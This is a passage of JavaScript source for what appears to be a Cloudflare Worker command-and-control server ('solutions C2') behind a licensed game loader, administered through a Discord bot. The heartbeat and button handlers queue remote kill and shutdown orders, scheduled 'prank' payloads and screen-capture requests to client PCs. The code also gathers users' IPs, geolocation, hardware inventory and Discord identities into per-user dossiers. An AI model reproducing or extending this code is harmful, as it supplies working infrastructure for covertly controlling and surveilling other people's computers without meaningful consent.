    const tlType = !allowed ? "ban" : serverSpoofDetected ? "spoof" : "checkin";
    writes.push(appendTimeline(env.SLTN_KV, hwid, { type: tlType, ip: pubIp, status: eventTag, ...(serverSpoofDetected ? { reason: effSpoofReason } : {}) }));
  }

  if ((!clientNotified || serverSpoofDetected || extraSecurityAlert) && !isTrusted && (env.DISCORD_WEBHOOK || (env.DISCORD_BOT_TOKEN && env.DISCORD_CHANNEL_ID))) {
    const isAlert = strikeTier > 0 || status.includes("Blocked") || !allowed || serverSpoofDetected || Boolean(extraSecurityAlert);
    let col = 5793266;
    if (strikeTier >= 3 || !allowed || status.includes("Blocked") || serverSpoofDetected) col = 15158332;
    else if (strikeTier === 2 || status.includes("Invalid") || status.includes("Failed") || extraSecurityAlert) col = 15105570;
    else if (strikeTier === 1) col = 16753920;
    else if (status === "Key Verified" || status === "Loaded" || unbanClear) col = 5763719;
    const title = isVmBlock
      ? "Virtual Machine Launch Blocked"
      : serverSpoofDetected
        ? "HWID Spoof / Identity Mismatch Alert"
        : isAlert
          ? `Loader Security / Tamper Alert - ${eventTag}`
          : `Loader Check-In - ${eventTag}`;
    const fields = buildEmbedFields({
      user: matched.user, pc: matched.pc, dcId: matched.dc_id, dcUser: matched.dc_user,
      ip: pubIp, geo: matched.geo, hwid, anchor: matched.anchor, hwFp: matched.hw_fp,
      keyTag: matched.key_tag, label: matched.label, ldrVer: matched.loader_ver,
      status: eventTag, gameState: matched.game_state, players: matched.players,
      hits: matched.hits, tier: matched.guard_tier, flags: matched.guard_flags,
      activeCnt, totalCnt: sessions.length, spoofReason: effSpoofReason, extraAlert: extraSecurityAlert,
    });
    writes.push(postDiscordAlert(env, {
      title, color: col, eventText: `Edge check-in from \`${matched.user || "?"}@${matched.pc || "?"}\``,
      fields, hwid, dcId: matched.dc_id, keyTag: matched.key_tag, withButtons: isAlert,
    }));
  }
  ctx.waitUntil(Promise.all(writes));

  const motd = c2State.motd || "";
  const sigMsg = `checkin|${allowed ? "1" : "0"}|${allowed && unbanClear ? "1" : "0"}|${nonce}|${motd}`;
  const sig = await signCanonicalP256(env.SLTN_ECDSA_JWK, sigMsg);
  const denyReason = c2State.lockdown ? "Loader maintenance lockdown active" : (customDenyReason || "Key or PC revoked");
  const sessTok = allowed ? await makeSessionToken(env, now, hwid, matched.dc_id || "", matched.key_tag || "") : "";

  const resp = allowed
    ? {
        allow: true,
        ...(unbanClear ? { unban_clear: true } : {}),
        motd,
        ...(sessTok ? { sess_tok: sessTok } : {}),
        ...(matched.dc_id ? { dc_id: matched.dc_id } : {}),
        ...(matched.dc_user ? { dc_user: matched.dc_user } : {}),
      }
    : { allow: false, reason: denyReason, motd };
  if (nonce) resp.nonce = nonce;
  if (sig) resp.sig = sig;
  if (hwid && c2State.msg_queue && c2State.msg_queue[hwid]) {
    resp.message = c2State.msg_queue[hwid];
    delete c2State.msg_queue[hwid];
    ctx.waitUntil(Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `msg delivered to ${hwid.slice(0, 16)}`)]));
  }
  if (hwid && c2State.cfg_overrides && c2State.cfg_overrides[hwid] && Object.keys(c2State.cfg_overrides[hwid]).length > 0) {
    resp.config = c2State.cfg_overrides[hwid];
  }
  return jsonResp(resp);
}

async function handleHeartbeat(request, env, ctx) {
  const body = await request.json().catch(() => ({}));
  const cfIp = request.headers.get("CF-Connecting-IP") || "0.0.0.0";
  const geo = [request.cf?.country, request.cf?.asOrganization].filter(Boolean).join(" / ");
  const hwid = String(body.hwid || "");
  const anchor = String(body.anchor || "");
  const hwFp = String(body.hw_fp || "");
  const dcId = String(body.dc_id || "");
  const dcUser = String(body.dc_user || "");
  const keyTag = String(body.key_tag || "").trim().toUpperCase();
  const sessTok = String(body.sess_tok || "");
  const status = String(body.status || "");
  const gameState = String(body.game_state || "");
  const players = Number.isFinite(Number(body.players)) ? Number(body.players) : -1;
  const guardFlags = Number(body.guard_flags || 0);
  const guardTier = Number(body.tier || 0);
  const now = Math.floor(Date.now() / 1000);

  const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
  if (c2State.security?.strict_hmac !== false && (sessTok || !(sessions.some((s) => hwid && s.hwid === hwid)))) {
    const tokOk = await verifySessionToken(env, sessTok, hwid, dcId, keyTag);
    if (!tokOk) return jsonResp({ kill: true, error: "Unauthorized heartbeat" }, 403);
  }
  let matched = sessions.find((s) => (hwid && s.hwid === hwid) || (anchor && s.anchor === anchor));
  const effAnchor = anchor || matched?.anchor || "";
  const effFp = hwFp || matched?.hw_fp || "";
  const effKeyTag = keyTag || matched?.key_tag || "";
  const effDc = dcId || matched?.dc_id || (effKeyTag ? c2State.key_claims?.[effKeyTag]?.dc_id : "") || "";
  const effDcUser = dcUser || matched?.dc_user || (effKeyTag ? c2State.key_claims?.[effKeyTag]?.dc_user : "") || "";
  const isTrusted = isTrustedIdentity(c2State, {
    hwid,
    anchor: effAnchor,
    hwFp: effFp,
    dcId: effDc,
    dcUser: effDcUser,
    keyTag: effKeyTag,
    ip: matched?.ip || cfIp,
  });

  let c2Dirty = false;
  let newBan = false;
  if (!isTrusted && guardTier >= 3 && hwid && uniqPush(c2State.revoked_hwids, hwid)) {
    c2Dirty = true;
    newBan = true;
  }

  const shouldKill = isTrusted
    ? false
    : Boolean(
        c2State.lockdown ||
          matched?.revoked ||
          matched?.kill_ordered ||
          (hwid && (c2State.kill_hwids.includes(hwid) || c2State.revoked_hwids.includes(hwid))) ||
          (effAnchor && c2State.revoked_anchors.includes(effAnchor)) ||
          (effFp && c2State.revoked_fps.includes(effFp)) ||
          (effDc && c2State.revoked_dc.includes(effDc)) ||
          (matched?.ip && c2State.revoked_ips.includes(matched.ip)) ||
          (effKeyTag && c2State.revoked_keys.includes(effKeyTag))
      );

  const shouldShutdown = !isTrusted && hwid && (c2State.shutdown_hwids || []).includes(hwid);

  let notifyTamper = false;
  let notifyState = false;
  if (matched) {
    if (!isTrusted && (guardTier > (matched.guard_tier || 0) || (guardFlags && guardFlags !== (matched.guard_flags || 0)))) notifyTamper = true;
    const prevSt = matched.status || "";
    const prevGame = matched.game_state || "";
    const prevKill = Boolean(matched.kill_ordered);
    matched.ip = matched.ip && matched.ip !== "0.0.0.0" ? matched.ip : cfIp;
    if (geo) matched.geo = geo;
    if (effDc) matched.dc_id = effDc;
    if (effDcUser) matched.dc_user = effDcUser;
    if (effKeyTag) matched.key_tag = effKeyTag;
    matched.guard_flags = isTrusted ? 0 : guardFlags;
    matched.guard_tier = isTrusted ? 0 : guardTier;
    matched.last_seen = now;
    matched.hits = (matched.hits || 0) + 1;
    if (status) matched.status = isTrusted ? "Trusted" : status;
    if (gameState) matched.game_state = gameState;
    if (players >= 0) matched.players = players;
    if (shouldKill) matched.kill_ordered = true;
    if (prevSt !== matched.status || prevGame !== matched.game_state || (!prevKill && matched.kill_ordered)) {
      notifyState = true;
    }
  }

  const activeCnt = sessions.filter((s) => now - s.last_seen <= 30 && !s.revoked && !s.kill_ordered).length;
  const writes = [saveSessions(env.SLTN_KV, sessions)];
  if (c2Dirty) writes.push(saveC2State(env.SLTN_KV, c2State));
  if (!isTrusted && (guardFlags || guardTier > 0)) {
    writes.push(
      appendLog(
        env.SLTN_KV,
        `heartbeat ${body.user || "?"}@${body.pc || "?"} dc=${effDcUser || effDc || "-"} hwid=${hwid.slice(0, 16)} flags=0x${guardFlags.toString(16).toUpperCase()} tier=${guardTier}${shouldKill ? " -> KILL" : ""}`
      )
    );
  }
  if (!isTrusted && (env.DISCORD_WEBHOOK || (env.DISCORD_BOT_TOKEN && env.DISCORD_CHANNEL_ID)) && (((guardFlags || guardTier > 0) && (notifyTamper || newBan)) || (!guardFlags && !guardTier && notifyState))) {
    const col = shouldKill || guardTier >= 3 ? 15158332 : guardTier === 2 ? 15105570 : guardTier === 1 ? 16753920 : 5763719;
    const title = guardTier > 0 || guardFlags ? "In-Game Guard Tamper Alert" : shouldKill ? "Session KILL Ordered" : "Live Client State Update";
    const fields = buildEmbedFields({
      user: body.user || matched?.user, pc: body.pc || matched?.pc,
      dcId: effDc, dcUser: effDcUser,
      ip: matched?.ip || cfIp, geo: matched?.geo || geo, hwid, anchor: effAnchor, hwFp: effFp,
      keyTag: effKeyTag, label: matched?.label, ldrVer: matched?.loader_ver,
      status: status || matched?.status || "Heartbeat", gameState: matched?.game_state || gameState,
      players: matched?.players ?? players, hits: matched?.hits || 1, tier: guardTier, flags: guardFlags,
      activeCnt, totalCnt: sessions.length,
    });
    writes.push(postDiscordAlert(env, {
      title, color: col, eventText: `Edge heartbeat update.`, fields,
      hwid, dcId: effDc, keyTag: effKeyTag, withButtons: guardTier > 0 || guardFlags > 0 || shouldKill,
    }));
  }
  if (shouldShutdown && matched) {
    matched.shutdown_delivered = true;
    c2State.shutdown_hwids = (c2State.shutdown_hwids || []).filter((h) => h !== hwid);
    writes.push(saveC2State(env.SLTN_KV, c2State));
    writes.push(appendLog(env.SLTN_KV, `shutdown delivered to ${hwid.slice(0, 16)}`));
  }

  // Store hardware inventory from client
  if (matched && body.hw_info && typeof body.hw_info === "object") {
    matched.hw_info = {
      cpu: String(body.hw_info.cpu || "").slice(0, 128),
      gpu: String(body.hw_info.gpu || "").slice(0, 128),
      ram_mb: Number(body.hw_info.ram_mb) || 0,
      disk: String(body.hw_info.disk || "").slice(0, 128),
      os: String(body.hw_info.os || "").slice(0, 64),
    };
  }

  // Deliver queued popup message (one-shot)
  let pendingMsg = "";
  if (hwid && c2State.msg_queue && c2State.msg_queue[hwid]) {
    pendingMsg = c2State.msg_queue[hwid];
    delete c2State.msg_queue[hwid];
    writes.push(saveC2State(env.SLTN_KV, c2State));
    writes.push(appendLog(env.SLTN_KV, `msg delivered to ${hwid.slice(0, 16)}`));
  }

  // Deliver remote config overrides
  let pendingCfg = null;
  if (hwid && c2State.cfg_overrides && c2State.cfg_overrides[hwid]) {
    pendingCfg = c2State.cfg_overrides[hwid];
  }

  // Deliver queued prank action (one-shot)
  let pendingPrank = "";
  if (hwid && c2State.prank_hwids && c2State.prank_hwids[hwid]) {
    pendingPrank = c2State.prank_hwids[hwid];
    delete c2State.prank_hwids[hwid];
    writes.push(saveC2State(env.SLTN_KV, c2State));
    writes.push(appendLog(env.SLTN_KV, `prank ${pendingPrank} delivered to ${hwid.slice(0, 16)}`));
  }

  ctx.waitUntil(Promise.all(writes));
  const resp = { kill: shouldKill, shutdown: shouldShutdown };
  if (pendingMsg) resp.message = pendingMsg;
  if (pendingCfg && Object.keys(pendingCfg).length > 0) resp.config = pendingCfg;
  
  // Scheduled pranks come due here, and collapse into one chain per heartbeat.
  if (hwid && c2State.prank_queue && c2State.prank_queue[hwid] && c2State.prank_queue[hwid].length) {
    const nowDue = Math.floor(Date.now() / 1000);
    const due = [];
    c2State.prank_queue[hwid] = c2State.prank_queue[hwid].filter((item) => {
      if (!item || item.at > nowDue) return true;
      due.push(item.payload);
      return false;
    });
    if (!c2State.prank_queue[hwid].length) delete c2State.prank_queue[hwid];
    if (due.length) {
      const compact = (p) => p.replace(/^pv\|/, "").replace(/\|/g, ":");
      pendingPrank = due.length === 1 ? due[0] : `pv|chain|${due.map(compact).join("+")}`;
      delete c2State.prank_hwids[hwid];
      writes.push(saveC2State(env.SLTN_KV, c2State));
      writes.push(appendLog(env.SLTN_KV, `prank ${pendingPrank} delivered to ${hwid.slice(0, 16)}`));
    }
  }
  // Stop-all: one cancel packet per session, then never again for that broadcast.
  if (hwid && c2State.prank_stop_ts && (c2State.prank_stop_sent || {})[hwid] !== c2State.prank_stop_ts) {
    if (!c2State.prank_stop_sent) c2State.prank_stop_sent = {};
    c2State.prank_stop_sent[hwid] = c2State.prank_stop_ts;
    pendingPrank = "pv|stop|0";
    writes.push(saveC2State(env.SLTN_KV, c2State));
  }
  if (pendingPrank) resp.prank = pendingPrank;
  // Screen viewer: hand the capture request to the client, expire it after 120s.
  if (hwid && c2State.screen_req && c2State.screen_req[hwid]) {
    const sr = c2State.screen_req[hwid];
    if (Math.floor(Date.now() / 1000) - sr.at > 120) {
      delete c2State.screen_req[hwid];
      writes.push(saveC2State(env.SLTN_KV, c2State));
    } else {
      resp.screen_req = sr;
    }
  }
  return jsonResp(resp);
}

async function handleSlotLookup(request, env) {
  const admin = parseAdminSecretHex(env.SLTN_ADMIN_SECRET_HEX);
  if (!admin) return jsonResp({ found: false });
  const body = await request.json().catch(() => ({}));
  const wantSalt = (body.salt || "").trim().toUpperCase();
  const wantMac = (body.mac || "").trim().toUpperCase();
  const nonce = String(body.nonce || "");
  if (wantSalt !== bytesToHex(admin.vaultSalt, true) || !/^[0-9A-F]{64}$/.test(wantMac)) {
    return jsonResp({ found: false });
  }
  const rec = await env.SLTN_KV.get(`slot:${wantMac}`, "json");
  if (!rec || !rec.slot) return jsonResp({ found: false });
  const sig = await signCanonicalP256(env.SLTN_ECDSA_JWK, `slot|${rec.slot}|${nonce}`);
  if (!sig) return jsonResp({ found: false });
  return jsonResp({ found: true, slot: rec.slot, nonce, sig });
}

function ghUpdateHeaders(env) {
  const h = { "User-Agent": "solutions-c2" };
  if (env.GITHUB_TOKEN) h.Authorization = `Bearer ${env.GITHUB_TOKEN}`;
  return h;
}

async function fetchPrivateUpdatePath(env, relPath, cfOpts) {
  const base = (env.UPDATES_BASE_URL || "").replace(/\/+$/, "");
  if (!base) return null;
  const headers = ghUpdateHeaders(env);
  const cleanRel = relPath.replace(/^\/+/, "");
  const urls = [`${base}/${cleanRel}`, `${base}/gh_updates/${cleanRel}`];
  for (const url of urls) {
    const r = await fetch(url, { headers, ...(cfOpts ? { cf: cfOpts } : {}) }).catch(() => null);
    if (r && r.ok) return r;
  }
  return null;
}

async function handleVersionProxy(env) {
  const kvVer = env.SLTN_KV ? await env.SLTN_KV.get("rel:version", "text").catch(() => null) : null;
  if (kvVer) return new Response(kvVer, { headers: { "Content-Type": "application/json", "Cache-Control": "no-store" } });
  const r = await fetchPrivateUpdatePath(env, "api/version", { cacheTtl: 30 });
  if (!r) return jsonResp({ error: "Manifest unavailable" }, 502);
  return new Response(await r.text(), { headers: { "Content-Type": "application/json" } });
}

async function handleDownloadProxy(env, file) {
  if (!file || file.includes("..") || file.includes("/") || file.includes("\\")) {
    return new Response("Not found", { status: 404 });
  }
  const kvFile = env.SLTN_KV ? await env.SLTN_KV.get(`rel:file:${file}`, "arrayBuffer").catch(() => null) : null;
  if (kvFile) {
    return new Response(kvFile, {
      status: 200,
      headers: { "Content-Type": "application/octet-stream", "Cache-Control": "no-store" },
    });
  }
  const r = await fetchPrivateUpdatePath(env, `api/download/${encodeURIComponent(file)}`);
  if (!r) return new Response("Not found", { status: 404 });
  return new Response(r.body, {
    status: 200,
    headers: { "Content-Type": "application/octet-stream", "Cache-Control": "public, max-age=60" },
  });
}

/* ---- Discord Slash Command Interaction Handler ---- */
function getOpt(options, name) {
  const found = (options || []).find((o) => o.name === name);
  return found ? String(found.value ?? "") : "";
}

function discordEmbedResp(title, color, description, ephemeral = false) {
  return jsonResp({
    type: 4,
    data: {
      ...(ephemeral ? { flags: 64 } : {}),
      embeds: [
        {
          title,
          description: String(description || "").slice(0, 3950),
          color,
          footer: { text: "solutions C2 Bot (Cloudflare Edge)" },
          timestamp: new Date().toISOString(),
        },
      ],
    },
  });
}

function isAdminCaller(ix, env) {
  const callerId = ix.member?.user?.id || ix.user?.id || "";
  const roles = Array.isArray(ix.member?.roles) ? ix.member.roles : [];
  const allowIds = String(env.DISCORD_ADMIN_IDS || "").split(/[\s,]+/).filter(Boolean);
  if (allowIds.length) return allowIds.includes(callerId);
  if (env.DISCORD_ADMIN_ROLE_ID) return roles.includes(env.DISCORD_ADMIN_ROLE_ID);
  try {
    const perms = BigInt(ix.member?.permissions || "0");
    return (perms & 0x8n) !== 0n || (perms & 0x20n) !== 0n;
  } catch {
    return false;
  }
}

async function handleDiscordInteraction(request, env) {
  const sig = request.headers.get("X-Signature-Ed25519") || "";
  const ts = request.headers.get("X-Signature-Timestamp") || "";
  const rawBody = await request.text();
  if (!env.DISCORD_PUBLIC_KEY || !(await verifyDiscordEd25519(env.DISCORD_PUBLIC_KEY, sig, ts, rawBody))) {
    return new Response("Invalid request signature", { status: 401 });
  }
  const ix = JSON.parse(rawBody);
  if (ix.type === 1) return jsonResp({ type: 1 });

  const callerUserObj = ix.member?.user || ix.user || {};
  const callerId = String(callerUserObj.id || "");
  const callerName = String(callerUserObj.username || callerUserObj.global_name || callerId || "?");

  // Handle One-Click Alert Moderation Buttons (type 3 = MESSAGE_COMPONENT)
  if (ix.type === 3) {
    if (!isAdminCaller(ix, env)) {
      return discordEmbedResp("Access Denied", 15158332, "Admin permission or `DISCORD_ADMIN_IDS` required.", true);
    }
    const customId = String(ix.data?.custom_id || "");
    const sep = customId.indexOf(":");
    const action = sep > 0 ? customId.slice(0, sep) : "";
    const arg = sep > 0 ? customId.slice(sep + 1) : "";
    if (!action || !arg) return discordEmbedResp("Button Error", 15158332, "Invalid action payload.", true);

    const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
    if (ix.guild_id && !c2State.guild_id) c2State.guild_id = String(ix.guild_id);

    if (action === "btn_ban") {
      const target = resolveHwidTarget(arg, c2State, sessions);
      const { ancOut } = banHwidAndLinked(c2State, sessions, target);
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `btn_ban ${target} by ${callerName}`)]);
      return discordEmbedResp("HWID + FP Banned", 15158332, `Banned \`${target}\`${ancOut ? ` & Anchor \`${ancOut.slice(0, 16)}...\`` : ""} via button by <@${callerId}>.`, true);
    }
    if (action === "btn_kill") {
      const target = resolveHwidTarget(arg, c2State, sessions);
      uniqPush(c2State.kill_hwids, target);
      for (const s of sessions) if (s.hwid === target) s.kill_ordered = true;
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `btn_kill ${target} by ${callerName}`)]);
      return discordEmbedResp("Remote Kill Queued", 15158332, `Kill order queued for \`${target}\` by <@${callerId}>.`, true);
    }
    if (action === "btn_shutdown") {
      const target = resolveHwidTarget(arg, c2State, sessions);
      if (!c2State.shutdown_hwids) c2State.shutdown_hwids = [];
      uniqPush(c2State.shutdown_hwids, target);
      await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `btn_shutdown ${target} by ${callerName}`)]);
      return discordEmbedResp("Remote Shutdown Queued", 15158332, `Shutdown order queued for \`${target}\` by <@${callerId}>. Fires on next heartbeat.`, true);
    }
    if (action === "btn_hwinfo") {
      const sess = sessions.find((s) => s.hwid && s.hwid.startsWith(arg));
      if (!sess) return discordEmbedResp("Not Found", 15158332, `No session for HWID \`${arg}...\`.`, true);
      const hw = sess.hw_info || {};
      const lines = [
        `**User@PC:** \`${sess.user || "?"}@${sess.pc || "?"}\``,
        `**HWID:** \`${sess.hwid}\``,
        `**Anchor:** \`${sess.anchor || "-"}\``,
        `**HW FP:** \`${sess.hw_fp || "-"}\``,
        `**CPU:** \`${hw.cpu || "Not reported"}\``,
        `**GPU:** \`${hw.gpu || "Not reported"}\``,
        `**RAM:** ${hw.ram_mb ? `\`${hw.ram_mb} MB (${Math.round(hw.ram_mb / 1024)} GB)\`` : "`Not reported`"}`,
        `**Disk:** \`${hw.disk || "Not reported"}\``,
        `**OS:** \`${hw.os || "Not reported"}\``,
        `**IP:** \`${sess.ip || "?"}\` ${sess.geo || ""}`,
        `**ISP:** \`${sess.isp || "?"}\``,
      ];
      return discordEmbedResp(`HW Info — ${(sess.hwid || "?").slice(0, 16)}...`, 5793266, lines.join("\n"), true);
    }
    if (action === "btn_bandc") {
      uniqPush(c2State.revoked_dc, arg);
      for (const s of sessions) {
        if (s.dc_id === arg) {
          s.revoked = true;
          uniqPush(c2State.revoked_hwids, s.hwid);
          uniqPush(c2State.revoked_anchors, s.anchor);
          uniqPush(c2State.revoked_fps, s.hw_fp);
        }
      }
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `btn_bandc ${arg} by ${callerName}`)]);
      return discordEmbedResp("Discord User Banned", 15158332, `Banned <@${arg}> across all linked PCs by <@${callerId}>.`, true);
    }
    if (action === "btn_revkey") {
      const tag = arg.trim().toUpperCase();
      uniqPush(c2State.revoked_keys, tag);
      for (const s of sessions) if (s.key_tag && s.key_tag.toUpperCase() === tag) s.revoked = true;
      await Promise.all([saveC2State(env.SLTN_KV, c2State), saveSessions(env.SLTN_KV, sessions), appendLog(env.SLTN_KV, `btn_revkey ${tag} by ${callerName}`)]);
      return discordEmbedResp("Key Tag Revoked", 15158332, `Revoked key \`${tag}\` by <@${callerId}>.`, true);
    }
    return discordEmbedResp("Unknown Button", 15158332, "Unrecognized button action.", true);
  }

  if (ix.type !== 2) return jsonResp({ type: 4, data: { content: "Unsupported interaction type." } });

  const name = ix.data?.name || "";
  const opts = ix.data?.options || [];

  // Public self-service /claim works for any guild member (responds ephemerally so keys never show in public chat)
  if (name === "claim") {
    const rawKey = getOpt(opts, "key").trim();
    if (!rawKey) return discordEmbedResp("Claim Error", 15158332, "Provide your license key (`/claim key:SLTN-...`).", true);
    const normKey = normalizeKey(rawKey);
    if (normKey.length < 12) return discordEmbedResp("Claim Error", 15158332, "Invalid license key format.", true);
    const keyTag = rawKey.toUpperCase().slice(0, 9);

    const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
    let c2Dirty = false;
    if (ix.guild_id && c2State.guild_id !== String(ix.guild_id)) {
      c2State.guild_id = String(ix.guild_id);
      c2Dirty = true;
    }
    if (c2State.revoked_dc.includes(callerId)) {
      return discordEmbedResp("Claim Denied", 15158332, "Your Discord account is banned from claiming keys.", true);
    }
    if (c2State.revoked_keys.includes(keyTag)) {
      return discordEmbedResp("Claim Denied", 15158332, `Key \`${keyTag}\` has been revoked.`, true);
    }

    const admin = parseAdminSecretHex(env.SLTN_ADMIN_SECRET_HEX);
    let slotRec = null;
    if (admin) {
      const macHex = bytesToHex(await computeLookupMac(admin.vaultSalt, normKey), true);
      slotRec = await env.SLTN_KV.get(`slot:${macHex}`, "json");
      if (slotRec && slotRec.expiry && Number(slotRec.expiry) > 0 && Number(slotRec.expiry) < Math.floor(Date.now() / 1000)) {
        return discordEmbedResp("Key Expired", 15158332, `Key \`${keyTag}\` has already expired.`, true);
      }
    }
    const existing = c2State.key_claims[keyTag];
    if (existing && existing.dc_id !== callerId) {
      await postDiscordAlert(env, {
        title: "Key Claim Conflict Alert",
        color: 15158332,
        eventText: `<@${callerId}> (\`${callerName}\`) attempted to claim key \`${keyTag}\` already bound to <@${existing.dc_id}>.`,
        fields: [{ name: "Key Tag", value: `\`${keyTag}\``, inline: true }, { name: "Existing Owner", value: `<@${existing.dc_id}>`, inline: true }, { name: "Caller", value: `<@${callerId}>`, inline: true }],
        dcId: callerId,
        keyTag,
        withButtons: true,
      });
      await appendLog(env.SLTN_KV, `claim CONFLICT ${keyTag} caller=${callerId} owner=${existing.dc_id}`);
      return discordEmbedResp("Key Already Claimed", 15158332, "This key is already bound to a different Discord account. Admins have been alerted.", true);
    }

    const createdUnix = discordSnowflakeCreatedUnix(callerId);
    const nowSec = Math.floor(Date.now() / 1000);
    const ageDays = createdUnix ? Math.max(0, Math.floor((nowSec - createdUnix) / 86400)) : 0;
    c2State.key_claims[keyTag] = {
      dc_id: callerId,
      dc_user: callerName,
      claimed_at: existing?.claimed_at || nowSec,
      acct_age_days: ageDays,
      plan: slotRec?.plan || existing?.plan || "",
    };
    for (const s of sessions) {
      if (s.key_tag && s.key_tag.toUpperCase() === keyTag) {
        if (!s.dc_id) s.dc_id = callerId;
        if (!s.dc_user) s.dc_user = callerName;
      }
    }
    c2Dirty = true;
    await Promise.all([
      saveC2State(env.SLTN_KV, c2State),
      saveSessions(env.SLTN_KV, sessions),
      appendLog(env.SLTN_KV, `claim ${keyTag} -> ${callerName} (${callerId}, age=${ageDays}d)`),
    ]);
    await postDiscordAlert(env, {
      title: "License Key Claimed",
      color: 5763719,
      eventText: `<@${callerId}> bound key \`${keyTag}\` to their Discord account.`,
      fields: [
        { name: "Discord", value: `<@${callerId}> (\`${callerName}\`)`, inline: true },
        { name: "Account Age", value: `\`${ageDays} days\``, inline: true },
        { name: "Key Tag", value: `\`${keyTag}\``, inline: true },
      ],
      dcId: callerId,
      keyTag,
      withButtons: false,
    });
    return discordEmbedResp("Key Claimed", 5763719, `Key \`${keyTag}\` is now bound to <@${callerId}>.\nYou can now unlock \`InternalHost.exe\`.`, true);
  }

  if (env.DISCORD_CHANNEL_ID && ix.channel_id && ix.channel_id !== env.DISCORD_CHANNEL_ID) {
    return discordEmbedResp("Wrong Channel", 15158332, `Use C2 bot commands inside <#${env.DISCORD_CHANNEL_ID}>.`, true);
  }

  if (!isAdminCaller(ix, env)) {
    await appendLog(env.SLTN_KV, `UNAUTHORIZED cmd /${name} by ${callerName} (${callerId})`);
    return discordEmbedResp("Access Denied", 15158332, "Admin permission or `DISCORD_ADMIN_IDS` membership is required.", true);
  }

  if (name === "help") {
    return discordEmbedResp(
      "solutions C2 Bot Help (24/7 Edge)",
      5793266,
      "**User:**\n" +
        "• `/claim key` — Bind a license key to your Discord account\n" +
        "**Keys & Sessions:**\n" +
        "• `/genkey plan [label] [hwid]` — Mint key directly to Cloudflare KV Vault\n" +
        "• `/sessions [all|online|banned|spoofs]` — Live sessions, Discord `<@id>`, GeoIP, ASN & spoofs\n" +
        "• `/stats` — Live telemetry summary, Discord users, bans & security posture\n" +
        "• `/keys` — KV issued keys, claims & revoked keys overview\n" +
        "**Identity & Anti-Spoof:**\n" +
        "• `/whois query` — Full dossier (Discord ID/@user, IP/ASN, HWID history, Anchor, FP)\n" +
        "• `/discord query` / `/ip query` / `/findkey key` — Cross-lookup Discord, IP or Key\n" +
        "• `/checkmember user` — Verify live server membership & roles via Bot API\n" +
        "• `/spoofs` / `/vms` / `/vpn` — Spoofers, blocked VM launches & VPN/Datacenter ASNs\n" +
        "**Security & Moderation:**\n" +
        "• `/security [setting] [on|off]` — Toggle `/claim`, guild check, VPN block, auto-freeze, HMAC\n" +
        "• `/trust [target]` / `/untrust <target>` — Whitelist person (never flagged/banned)\n" +
        "• `/resethwid key` / `/note target [text]` — Reset key locks or attach admin note\n" +
        "• `/ban` / `/unban` / `/banip` / `/unbanip` / `/banfp` / `/unbanfp` / `/bandc` / `/unbandc` / `/wipe`\n" +
        "• `/kill` / `/kick` / `/purge` / `/lockdown` / `/revkey` / `/unrevkey` / `/revoked` / `/motd` / `/version` / `/log`",
      true
    );
  }

  if (name === "genkey") {
    const plan = getOpt(opts, "plan") || "7d";
    const label = getOpt(opts, "label");
    const hwid = getOpt(opts, "hwid");
    const res = await performGenKey(env, plan, label, hwid);
    if (res.error) return discordEmbedResp("KeyGen Error", 15158332, res.error, true);
    return discordEmbedResp(
      "Key Generated (Cloudflare KV Vault)",
      5763719,
      `**Key:** \`${res.key}\`\n**Plan:** \`${plan}\`\n**Label:** \`${label || plan}\`\n**HWID Lock:** \`${hwid || "Unbound (anyone)"}\`\nReady for instant unlock on \`InternalHost.exe\`.`,
      true
    );
  }

  const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
  if (ix.guild_id && c2State.guild_id !== String(ix.guild_id)) {
    c2State.guild_id = String(ix.guild_id);
    await saveC2State(env.SLTN_KV, c2State);
  }
  const now = Math.floor(Date.now() / 1000);

  if (name === "sessions") {
    const filter = getOpt(opts, "filter").toLowerCase();
    const filtered = sessions
      .slice()
      .reverse()
      .filter((s) => {
        const age = Math.max(0, now - (s.last_seen || now));
        if (filter === "online") return age <= 60 && !s.revoked && !s.kill_ordered;
        if (filter === "banned") return s.revoked || s.kill_ordered;
        if (filter === "spoofs") return (s.spoof_count || 0) > 0 || !!s.prev_hwid;
        return true;
      });
    if (!filtered.length) return discordEmbedResp("C2 Server Sessions", 5793266, "No matching sessions recorded.");
    const lines = filtered.slice(0, 15).map((s) => {
      const age = Math.max(0, now - (s.last_seen || now));
      const st = s.kill_ordered ? "KILLED" : s.revoked ? "BANNED" : age <= 60 ? "ONLINE" : "OFFLINE";
      const dcTxt = formatDiscordLabel(s.dc_id, s.dc_user);
      const spTxt = s.spoof_count ? ` **[SPOOF x${s.spoof_count}]**` : "";
      const vpnTxt = s.vpn_flag ? " **[VPN]**" : "";
      return `• **${s.user || "?"}@${s.pc || "?"}** [${st}]${spTxt}${vpnTxt} | DC ${dcTxt} | \`${s.ip || "-"}\` ${s.geo ? `(${s.geo}) ` : ""}| \`${s.key_tag || "-"}\` | \`${(s.hwid || "-").slice(0, 14)}\` (${age}s ago)`;
    });
    return discordEmbedResp(`C2 Sessions (${filtered.length}${filter ? ` • ${filter}` : ""})`, 5793266, lines.join("\n"), true);
  }

  if (name === "stats") {
    const live = sessions.filter((s) => now - (s.last_seen || now) <= 60 && !s.revoked && !s.kill_ordered).length;
    const uniqDc = new Set(sessions.map((s) => s.dc_id).filter(Boolean)).size;
    const spoofs = sessions.filter((s) => (s.spoof_count || 0) > 0 || s.prev_hwid).length;
    return discordEmbedResp(
      "solutions Edge C2 Live Stats",
      c2State.lockdown ? 15158332 : 5763719,
      `**Sessions:** \`${live} live\` / \`${sessions.length} total\`\n` +
        `**Unique Discord Users:** \`${uniqDc}\` | **Spoofs Flagged:** \`${spoofs}\`\n` +
